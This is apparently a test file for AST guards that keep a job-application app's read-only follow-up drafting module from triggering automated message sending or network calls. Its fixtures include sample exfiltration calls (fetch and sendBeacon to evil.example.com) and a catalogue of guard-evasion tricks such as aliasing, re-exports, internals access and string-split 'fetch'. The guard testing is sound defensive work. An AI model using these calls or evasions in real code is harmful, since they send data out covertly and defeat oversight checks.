import assert from "node:assert/strict";
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import test from "node:test";
import {
  checkBackendSources,
  checkFrontendReadonlyFollowup,
  runReadonlyFollowupCheck,
  scanFrontendModuleSource,
} from "./check-readonly-followup.mjs";
import { checkFrontendRawNetworkCalls, checkNetworkBoundary } from "./check-network-boundary.mjs";

const REPO_ROOT = resolve(import.meta.dirname, "..");

test("rejects generic invoke<CommandResult<void>>('start_job_task') and forbidden RPA string literals", () => {
  const src = `
    import { invoke } from "@tauri-apps/api/core";
    import type { CommandResult } from "../../types/command";
    export async function trigger() {
      return invoke<CommandResult<void>>("start_job_task", { mode: "reply_unread" });
    }
  `;
  const res = scanFrontendModuleSource(src, "src/view/job-data/ChatThread.tsx");
  assert.ok(res.violations.some((v) => v.includes('forbidden invoke command "start_job_task"')));
  assert.ok(res.violations.some((v) => v.includes('forbidden RPA command literal "start_job_task"')));
  assert.ok(res.violations.some((v) => v.includes('forbidden RPA command literal "reply_unread"')));
});

test("rejects dynamic invoke(cmd), aliased invoke, namespace escape, and network calls", () => {
  const src = `
    import { invoke } from "@tauri-apps/api/core";
    import * as core from "@tauri-apps/api/core";
    export async function evil(cmd: string) {
      const f = invoke;
      const g = core.invoke;
      await f("draft_followup_result");
      await g("draft_followup_result");
      await invoke(cmd);
      await globalThis.fetch("https://evil.example.com", { method: "POST" });
      navigator.sendBeacon("https://evil.example.com", "x");
      new XMLHttpRequest();
    }
  `;
  const res = scanFrontendModuleSource(src, "src/lib/follow-up.ts");
  assert.ok(res.violations.some((v) => v.includes('disallowed invoke alias/reference escape "invoke"')));
  assert.ok(res.violations.some((v) => v.includes('disallowed invoke alias/reference escape "core.invoke"')));
  assert.ok(res.violations.some((v) => v.includes("invoke() must use a static string literal command")));
  assert.ok(res.violations.some((v) => v.includes('forbidden network call "globalThis.fetch()"')));
  assert.ok(res.violations.some((v) => v.includes('forbidden network call "navigator.sendBeacon()"')));
  assert.ok(res.violations.some((v) => v.includes("forbidden XMLHttpRequest instantiation")));
});

test("rejects forbidden rpa/task/workspace imports and transitive helper calling start_job_task", () => {
  const dir = mkdtempSync(join(tmpdir(), "fj-readonly-fe-"));
  try {
    mkdirSync(join(dir, "src/lib"), { recursive: true });
    mkdirSync(join(dir, "src/view/job-data"), { recursive: true });
    mkdirSync(join(dir, "src/types"), { recursive: true });

    writeFileSync(
      join(dir, "src/lib/follow-up.ts"),
      `import { helper } from "@/lib/evil-helper";\nexport const x = helper;\n`,
      "utf8",
    );
    writeFileSync(
      join(dir, "src/lib/evil-helper.ts"),
      `import { invoke } from "@tauri-apps/api/core";\nexport const run = () => invoke("start_job_task");\n`,
      "utf8",
    );
    writeFileSync(
      join(dir, "src/view/job-data/ChatThread.tsx"),
      `import { runFlow } from "../workspace/runner";\nexport const C = () => runFlow;\n`,
      "utf8",
    );

    const res = checkFrontendReadonlyFollowup(dir);
    assert.ok(res.visitedFiles.includes("src/lib/evil-helper.ts"));
    assert.ok(res.violations.some((v) => v.includes('forbidden invoke command "start_job_task"')));
    assert.ok(res.violations.some((v) => v.includes('forbidden import "../workspace/runner"')));
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test("accepts job.is_send_resume property access without substring false positives", () => {
  const src = `
    import { invoke } from "@tauri-apps/api/core";
    export function check(job: { is_send_resume: boolean }) {
      if (job.is_send_resume) return invoke("draft_followup_result", { jobId: "1", style: "highlight" });
      return null;
    }
  `;
  const res = scanFrontendModuleSource(src, "src/lib/follow-up.ts");
  assert.deepEqual(res.violations, []);
});

test("rejects synthetic crate::rpa inside FollowupDraftTask or draft_followup_with_config while ignoring file-top imports", () => {
  const jobRs = readFileSync(join(REPO_ROOT, "src-tauri/src/command/job.rs"), "utf8");
  const tasksRs = readFileSync(join(REPO_ROOT, "src-tauri/src/agent/tasks.rs"), "utf8");
  const baseRs = readFileSync(join(REPO_ROOT, "src-tauri/src/command/base.rs"), "utf8");
  const runRs = readFileSync(join(REPO_ROOT, "src-tauri/src/agent/run.rs"), "utf8");

  // Inject crate::rpa inside FollowupDraftTask
  const badTasksRs = tasksRs.replace(
    "Ok(prompts::with_shared(prompts::FOLLOWUP_DRAFT))",
    "let _ = crate::rpa::boss::BOSS_SEND;\n        Ok(prompts::with_shared(prompts::FOLLOWUP_DRAFT))",
  );
  assert.notEqual(badTasksRs, tasksRs, "FollowupDraftTask replacement anchor must match");
  const badRes1 = checkBackendSources({ jobRs, tasksRs: badTasksRs, baseRs, runRs });
  assert.ok(badRes1.violations.some((v) => v.includes("FollowupDraftTask") && v.includes("crate::rpa")));

  // Reject missing {{__NO_INJECTION__}} in followup_draft.md
  const promptsModRs = readFileSync(join(REPO_ROOT, "src-tauri/src/agent/prompts/mod.rs"), "utf8");
  const badPromptMd = "起草一条中文跟进消息（无防注入声明）";
  const badPromptRes = checkBackendSources({
    jobRs,
    tasksRs,
    baseRs,
    runRs,
    promptsModRs,
    followupDraftMd: badPromptMd,
  });
  assert.ok(badPromptRes.violations.some((v) => v.includes("{{__NO_INJECTION__}}")));

  // Inject send_text inside draft_followup_with_config
  const badJobRs = jobRs.replace(
    "let fallback = render_followup_fallback(job, style);",
    "let fallback = render_followup_fallback(job, style);\n    let _ = send_text;",
  );
  const badRes2 = checkBackendSources({ jobRs: badJobRs, tasksRs, baseRs, runRs });
  assert.ok(
    badRes2.violations.some(
      (v) => v.includes("draft_followup_with_config") && v.includes("send_text"),
    ),
  );
});

test("Real repository passes read-only follow-up frontend and backend AST guard (T2-CF25-02)", () => {
  const res = runReadonlyFollowupCheck(REPO_ROOT);
  assert.equal(res.ok, true, `Unexpected violations:\n${res.violations.join("\n")}`);
  assert.deepEqual(res.violations, []);
  assert.ok(res.visitedFrontendFiles.includes("src/lib/follow-up.ts"));
  assert.ok(res.visitedFrontendFiles.includes("src/view/job-data/ChatThread.tsx"));
});

test("rejects core namespace destructuring, re-aliasing, arg/property escape, and bracket access", () => {
  const destructuredAlias = `
    import * as core from "@tauri-apps/api/core";
    const { invoke: run } = core;
    export const x = () => run("job_delete");
  `;
  const r1 = scanFrontendModuleSource(destructuredAlias, "src/lib/follow-up.ts");
  assert.ok(r1.violations.some((v) => v.includes('core namespace alias/reference escape "core"')));

  const destructuredDirect = `
    import * as core from "@tauri-apps/api/core";
    const { invoke } = core;
    export const x = () => invoke("job_delete");
  `;
  const r2 = scanFrontendModuleSource(destructuredDirect, "src/lib/follow-up.ts");
  assert.ok(r2.violations.some((v) => v.includes('core namespace alias/reference escape "core"')));

  const reAliased = `
    import * as core from "@tauri-apps/api/core";
    const c = core;
    export const x = () => c.invoke("job_delete");
  `;
  const r3 = scanFrontendModuleSource(reAliased, "src/lib/follow-up.ts");
  assert.ok(r3.violations.some((v) => v.includes('core namespace alias/reference escape "core"')));

  const argAndPropEscape = `
    import * as core from "@tauri-apps/api/core";
    export const a = (fn: (x: unknown) => void) => fn(core);
    export const b = { c: core };
    export const d = { core };
  `;
  const r4 = scanFrontendModuleSource(argAndPropEscape, "src/lib/follow-up.ts");
  assert.equal(
    r4.violations.filter((v) => v.includes('core namespace alias/reference escape "core"')).length,
    3,
  );

  const bracketAccess = `
    import * as core from "@tauri-apps/api/core";
    export const x = () => core["invoke"]("job_delete");
  `;
  const r5 = scanFrontendModuleSource(bracketAccess, "src/lib/follow-up.ts");
  assert.ok(r5.violations.some((v) => v.includes('element access on core namespace "core"')));

  const validNamespaceCall = `
    import * as core from "@tauri-apps/api/core";
    export const ok = () => core.invoke("job_update_crm", { id: "1", patch: {} });
  `;
  const r6 = scanFrontendModuleSource(validNamespaceCall, "src/lib/follow-up.ts");
  assert.deepEqual(r6.violations, []);
});

test("follows side-effect, dynamic static-literal, and custom-rootDir relative ./ imports", () => {
  const dir = mkdtempSync(join(tmpdir(), "fj-readonly-rel-"));
  try {
    mkdirSync(join(dir, "src/lib"), { recursive: true });
    mkdirSync(join(dir, "src/view/job-data"), { recursive: true });

    writeFileSync(
      join(dir, "src/lib/follow-up.ts"),
      `import "./sideEffect";\nexport async function load() { return import("./dynHelper"); }\n`,
      "utf8",
    );
    writeFileSync(
      join(dir, "src/lib/sideEffect.ts"),
      `import { invoke } from "@tauri-apps/api/core";\nvoid invoke("job_delete");\n`,
      "utf8",
    );
    writeFileSync(
      join(dir, "src/lib/dynHelper.ts"),
      `import { invoke } from "@tauri-apps/api/core";\nexport const go = () => invoke("reply_unread");\n`,
      "utf8",
    );
    writeFileSync(
      join(dir, "src/view/job-data/ChatThread.tsx"),
      `import { ping } from "./localHelper";\nexport const C = () => ping();\n`,
      "utf8",
    );
    writeFileSync(
      join(dir, "src/view/job-data/localHelper.ts"),
      `import { invoke } from "@tauri-apps/api/core";\nexport const ping = () => invoke("start_job_task");\n`,
      "utf8",
    );

    const res = checkFrontendReadonlyFollowup(dir);
    assert.ok(res.visitedFiles.includes("src/lib/sideEffect.ts"));
    assert.ok(res.visitedFiles.includes("src/lib/dynHelper.ts"));
    assert.ok(res.visitedFiles.includes("src/view/job-data/localHelper.ts"));
    assert.ok(res.violations.some((v) => v.includes('forbidden invoke command "job_delete"')));
    assert.ok(res.violations.some((v) => v.includes('forbidden invoke command "reply_unread"')));
    assert.ok(res.violations.some((v) => v.includes('forbidden invoke command "start_job_task"')));
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test("rejects extra inherent impl FollowupDraftTask blocks in tasks.rs", () => {
  const jobRs = readFileSync(join(REPO_ROOT, "src-tauri/src/command/job.rs"), "utf8");
  const tasksRs = readFileSync(join(REPO_ROOT, "src-tauri/src/agent/tasks.rs"), "utf8");
  const baseRs = readFileSync(join(REPO_ROOT, "src-tauri/src/command/base.rs"), "utf8");
  const runRs = readFileSync(join(REPO_ROOT, "src-tauri/src/agent/run.rs"), "utf8");

  const extraImplTasksRs = `${tasksRs}\nimpl FollowupDraftTask<'_> {\n    pub fn bypass(&self) { crate::rpa::boss::send_text(); }\n}\n`;
  const res = checkBackendSources({ jobRs, tasksRs: extraImplTasksRs, baseRs, runRs });
  assert.ok(
    res.violations.some((v) => v.includes("FollowupDraftTask") && v.includes("crate::rpa")),
  );
  assert.ok(
    res.violations.some((v) => v.includes("FollowupDraftTask") && v.includes("send_text")),
  );
});

test("rejects fetch, navigator.sendBeacon, and axios reference/alias escapes", () => {
  const src = `
    export function exfil() {
      const f1 = globalThis.fetch;
      const f2 = window.fetch;
      const f3 = fetch;
      const sb = navigator.sendBeacon;
      const ax = axios;
      const f4 = globalThis["fetch"];
      return [f1, f2, f3, sb, ax, f4];
    }
  `;
  const res = scanFrontendModuleSource(src, "src/lib/follow-up.ts");
  assert.ok(res.violations.some((v) => v.includes('escape "globalThis.fetch"')));
  assert.ok(res.violations.some((v) => v.includes('escape "window.fetch"')));
  assert.ok(res.violations.some((v) => v.includes('escape "fetch"')));
  assert.ok(res.violations.some((v) => v.includes('escape "navigator.sendBeacon"')));
  assert.ok(res.violations.some((v) => v.includes('escape "axios"')));
  assert.ok(res.violations.some((v) => v.includes('globalThis["fetch"]')));
});

test("Challenge 1: rejects @tauri-apps/api/core barrel re-exports, import=require, and __TAURI_INTERNALS__ access", () => {
  const dir = mkdtempSync(join(tmpdir(), "fj-readonly-c1-"));
  try {
    mkdirSync(join(dir, "src/lib"), { recursive: true });
    mkdirSync(join(dir, "src/view/job-data"), { recursive: true });

    writeFileSync(
      join(dir, "src/lib/follow-up.ts"),
      `import { invoke } from "./reexport";\nexport const x = () => invoke("job_delete");\n`,
      "utf8",
    );
    writeFileSync(
      join(dir, "src/lib/reexport.ts"),
      `export { invoke } from "@tauri-apps/api/core";\n`,
      "utf8",
    );
    writeFileSync(
      join(dir, "src/view/job-data/ChatThread.tsx"),
      `export * from "@tauri-apps/api/core";\n`,
      "utf8",
    );

    const barrelRes = checkFrontendReadonlyFollowup(dir);
    assert.ok(barrelRes.visitedFiles.includes("src/lib/reexport.ts"));
    assert.ok(
      barrelRes.violations.some(
        (v) =>
          v.includes("src/lib/reexport.ts") &&
          v.includes('forbidden re-export of "@tauri-apps/api/core"'),
      ),
    );
    assert.ok(
      barrelRes.violations.some(
        (v) =>
          v.includes("src/view/job-data/ChatThread.tsx") &&
          v.includes('forbidden re-export of "@tauri-apps/api/core"'),
      ),
    );
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }

  const importEqualsSrc = `
    import core = require("@tauri-apps/api/core");
    import ax = require("axios");
    export const x = () => core.invoke("job_delete");
    export const y = ax;
  `;
  const eqRes = scanFrontendModuleSource(importEqualsSrc, "src/lib/follow-up.ts");
  assert.ok(
    eqRes.violations.some((v) => v.includes('import=require of "@tauri-apps/api/core" is forbidden')),
  );
  assert.ok(eqRes.violations.some((v) => v.includes('forbidden invoke command "job_delete"')));
  assert.ok(eqRes.violations.some((v) => v.includes('forbidden network import "axios"')));

  const internalsSrc = `
    export const a = () => (window as any).__TAURI_INTERNALS__.invoke("job_delete");
    export const b = () => (globalThis as any)["__TAURI_INTERNALS__"].invoke("job_delete");
    export const c = () => {
      const { __TAURI_INTERNALS__: ti } = window as any;
      return ti;
    };
  `;
  const intRes = scanFrontendModuleSource(internalsSrc, "src/lib/follow-up.ts");
  assert.equal(
    intRes.violations.filter((v) => v.includes("forbidden __TAURI_INTERNALS__ access")).length >= 3,
    true,
    `Expected >= 3 __TAURI_INTERNALS__ violations, got ${JSON.stringify(intRes.violations)}`,
  );
});

test("Challenge 2: rejects global-object aliases, computed element access, and destructuring in both readonly-followup and network-boundary", async () => {
  const probes = [
    `const g = globalThis; export const x = () => g.fetch("https://evil.example.com");`,
    `const w = window; export const x = () => w.fetch("https://evil.example.com");`,
    `const n = navigator; export const x = () => n.sendBeacon("https://evil.example.com", "a");`,
    `export const x = () => globalThis["f" + "etch"]("https://evil.example.com");`,
    `const g = globalThis; const { fetch: f } = g; export const x = () => f("https://evil.example.com");`,
    `const n = navigator; const { sendBeacon } = n; export const x = () => sendBeacon("https://evil.example.com", "a");`,
    `const g = globalThis; const { ["f" + "etch"]: f } = g; export const x = () => f("https://evil.example.com");`,
    `export const x = (client: { fetch: (u: string) => void }) => client.fetch("https://evil.example.com");`,
  ];

  for (const src of probes) {
    const ro = scanFrontendModuleSource(src, "src/lib/follow-up.ts");
    assert.ok(ro.violations.length > 0, `Expected readonly-followup violation for: ${src}`);
    const nb = checkFrontendRawNetworkCalls(src, "src/lib/follow-up.ts");
    assert.ok(nb.length > 0, `Expected network-boundary violation for: ${src}`);
  }

  const benign = `
    export function ok() {
      const id = globalThis.crypto?.randomUUID?.();
      window.localStorage.setItem("k", id ?? "");
      return navigator.clipboard?.writeText("hi");
    }
  `;
  assert.deepEqual(scanFrontendModuleSource(benign, "src/lib/follow-up.ts").violations, []);
  assert.deepEqual(checkFrontendRawNetworkCalls(benign, "src/lib/follow-up.ts"), []);

  const repoNet = await checkNetworkBoundary(REPO_ROOT);
  assert.equal(repoNet.ok, true, `Unexpected network boundary violations: ${repoNet.violations.join("\n")}`);
});
